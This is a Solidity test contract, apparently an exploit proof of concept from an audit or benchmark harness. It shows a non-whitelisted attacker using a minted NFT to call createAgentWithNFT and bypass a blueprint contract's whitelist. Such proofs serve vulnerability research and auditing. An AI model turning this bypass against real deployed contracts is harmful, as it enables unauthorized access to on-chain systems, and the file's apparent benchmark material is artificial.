// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xBEEF);
        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes32 pid = keccak256("whitelist-bypass-project");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "base64Proposal",
            address(0),
            "https://server",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent not created"
        );
    }
}
